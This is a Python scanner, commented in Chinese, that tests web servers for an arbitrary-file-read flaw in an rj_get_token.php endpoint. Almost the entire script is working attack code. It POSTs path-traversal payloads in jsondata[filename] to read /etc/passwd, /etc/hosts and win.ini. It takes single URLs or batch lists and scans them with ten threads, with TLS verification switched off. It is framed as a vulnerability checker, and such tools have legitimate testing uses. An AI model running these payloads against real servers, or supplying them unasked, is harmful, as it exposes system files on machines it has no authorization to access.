import requests
import argparse
import json

requests.packages.urllib3.disable_warnings()
from multiprocessing.dummy import Pool


# 接受输入得内容
def main():
    parse = argparse.ArgumentParser(description="任意文件读取漏洞检测")
    parse.add_argument('-u', '--url', dest='url', type=str, help='请输入URL地址')
    parse.add_argument('-f', '--file', dest='file', type=str, help='请选择批量文件')
    args = parse.parse_args()
    url = args.url
    file = args.file
    if url:
        # 单URL检测
        check(url)
    elif file:
        # 批量检测
        urls = list_file(file)
        pool = Pool(10)
        pool.map(check, urls)
    else:
        print("请输入参数！")


# 文件处理函数
def list_file(file):
    urls = []
    with open(file, 'r', encoding='utf-8') as f:
        for i in f:
            urls.append(i.strip())
    return urls


# 漏洞检测函数
def check(target):
    """
    检测单个目标是否存在任意文件读取漏洞
    """
    # 清理URL
    target = target.strip()
    if not target:
        return False

    # 自动添加协议
    if not target.startswith('http://') and not target.startswith('https://'):
        # 先尝试HTTPS，再尝试HTTP
        protocols = ['https://', 'http://']
    else:
        protocols = ['']

    for protocol_prefix in protocols:
        full_url = f"{protocol_prefix}{target}" if protocol_prefix else target
        full_url = full_url.rstrip('/')

        # 构造测试URL
        test_urls = [
            f"{full_url}/php/rj_get_token.php",
            f"{full_url}/rj_get_token.php"
        ]

        for test_url in test_urls:
            try:
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/57.0.2021.49 Safari/537.36',
                    'Content-Type': 'application/x-www-form-urlencoded',
                }

                # 测试payload - 读取常见文件
                test_payloads = [
                    {
                        'jsondata[url]': 'getjson.php',
                        'jsondata[filename]': '../../../../../../etc/passwd'
                    },
                    {
                        'jsondata[url]': 'getjson.php',
                        'jsondata[filename]': '..\\..\\..\\..\\..\\windows\\win.ini'
                    },
                    {
                        'jsondata[url]': 'getjson.php',
                        'jsondata[filename]': '../../../../../../etc/hosts'
                    }
                ]

                for payload in test_payloads:
                    try:
                        res = requests.post(test_url, data=payload, headers=headers, verify=False, timeout=5)

                        if res.status_code == 200:
                            # 检查响应是否符合预期格式
                            if 'res":"1"' in res.text:
                                # 尝试解析JSON响应
                                try:
                                    # 找到JSON部分
                                    start = res.text.find('{')
                                    end = res.text.rfind('}') + 1
                                    if start >= 0 and end > start:
                                        json_str = res.text[start:end]
                                        response_data = json.loads(json_str)

                                        if response_data.get('res') == '1' and 'data' in response_data:
                                            print(f"[+] {full_url} 存在漏洞")
                                            return True
                                except:
                                    # 如果JSON解析失败，但有res":"1"特征，也认为是漏洞
                                    print(f"[+] {full_url} 存在漏洞")
                                    return True

                    except requests.exceptions.RequestException:
                        continue

            except Exception as e:
                # 连接异常，尝试下一个协议
                break

    # 所有尝试都失败
    print(f"[-] {target} 不存在漏洞")
    return False


if __name__ == '__main__':
    banner = """
    ██████╗ ██████╗  ██████╗      ██╗███████╗ ██████╗ ██████╗ ███████╗██████╗ 
    ██╔══██╗██╔══██╗██╔═══██╗     ██║██╔════╝██╔═══██╗██╔══██╗██╔════╝██╔══██╗
    ██████╔╝██████╔╝██║   ██║     ██║█████╗  ██║   ██║██║  ██║█████╗  ██████╔╝
    ██╔═══╝ ██╔══██╗██║   ██║██   ██║██╔══╝  ██║   ██║██║  ██║██╔══╝  ██╔══██╗
    ██║     ██║  ██║╚██████╔╝╚█████╔╝███████╗╚██████╔╝██████╔╝███████╗██║  ██║
    ╚═╝     ╚═╝  ╚═╝ ╚═════╝  ╚════╝ ╚══════╝ ╚═════╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝

    任意文件读取漏洞检测工具
    漏洞描述: 通过POST参数jsondata[filename]可读取服务器任意文件
    """
    print(banner)
    main()